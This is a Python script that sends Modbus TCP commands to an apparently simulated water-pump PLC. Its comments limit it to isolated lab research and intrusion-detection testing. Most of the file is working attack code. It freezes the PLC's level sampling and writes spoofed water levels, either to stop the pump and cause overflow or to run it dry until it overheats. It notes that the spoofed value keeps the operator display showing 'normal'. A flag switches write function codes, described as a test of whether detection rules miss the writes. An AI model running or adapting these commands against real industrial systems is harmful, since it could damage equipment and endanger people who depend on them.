#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""
【使用範圍聲明 / Authorized Use Only】
本腳本僅供授權隔離實驗環境（OT/ICS 虛擬網段）、安全研究與偵測規則驗證使用。
嚴禁在未經明確書面授權之真實工控系統或第三方網路執行任何讀取、寫入或測試指令。

攻擊與維護測試腳本（pymodbus==3.6.9），直接對模擬現場設備下達 Modbus TCP 指令。

recon     唯讀偵察：讀取回報水位、取樣間隔與抽水機狀態
freeze    寫入取樣間隔＝65535 秒，凍結回報水位更新
fake      寫入指定回報水位（預設 90 cm，低於停機門檻，使 PLC 停止抽水機）
attack    攻擊一：freeze＋fake(90)，偽造低水位 → PLC 停止抽水機 → 實際水位上升 → 溢流
overdrive 攻擊二：freeze＋fake(160)，偽造高水位 → PLC 持續啟動抽水機 → 水池抽乾 → 乾抽過熱毀損
          （160 >= PLC 啟動門檻 150，且 < HMI 高水位警報 180，攻擊期間 HMI 仍顯示「正常」）
maint     合法維護：修改取樣間隔為指定值（預設 5 秒），測試 IDS 是否誤報
restore   還原取樣間隔為 2 秒（復原取樣更新）

--fc16  改用功能碼 16（寫入多個暫存器）送出，測試偵測規則漏報
--value 覆寫 fake／overdrive 要寫入的回報水位
用法：python3 modbus_ops.py --field 172.30.0.10 attack
     python3 modbus_ops.py --field 172.30.0.10 overdrive
"""
import argparse
from datetime import datetime

from pymodbus.client import ModbusTcpClient


def write(c, addr, val, fc16):
    r = c.write_registers(addr, [val], slave=1) if fc16 else c.write_register(addr, val, slave=1)
    fc = 16 if fc16 else 6
    ok = "成功" if not r.isError() else f"失敗 {r}"
    # 註：保留原始輸出字樣以與實驗截圖一致
    print(f"[{datetime.now():%H:%M:%S}] 功能碼 {fc} 寫入 保持寄存器 {addr} = {val}：{ok}", flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--field", default="172.30.0.10")
    ap.add_argument("--port", type=int, default=502)
    ap.add_argument("--fc16", action="store_true")
    ap.add_argument("--value", type=int, default=None)
    ap.add_argument("cmd", choices=["recon", "freeze", "fake", "attack", "overdrive", "maint", "restore"])
    a = ap.parse_args()
    c = ModbusTcpClient(a.field, port=a.port)
    if not c.connect():
        raise SystemExit(f"無法連線 {a.field}:{a.port}")
    if a.cmd == "recon":
        hr = c.read_holding_registers(0, 2, slave=1).registers
        co = c.read_coils(0, 1, slave=1).bits[0]
        print(f"偵察：回報水位 {hr[0]} cm、取樣間隔 {hr[1]} 秒、抽水機 {'運轉' if co else '停止'}")
    if a.cmd in ("freeze", "attack", "overdrive"):
        write(c, 1, 65535, a.fc16)
    if a.cmd in ("fake", "attack"):
        write(c, 0, a.value if a.value is not None else 90, a.fc16)
    if a.cmd == "overdrive":
        write(c, 0, a.value if a.value is not None else 160, a.fc16)
    if a.cmd == "maint":
        write(c, 1, a.value if a.value is not None else 5, a.fc16)
    if a.cmd == "restore":
        write(c, 1, 2, a.fc16)
    c.close()


if __name__ == "__main__":
    main()
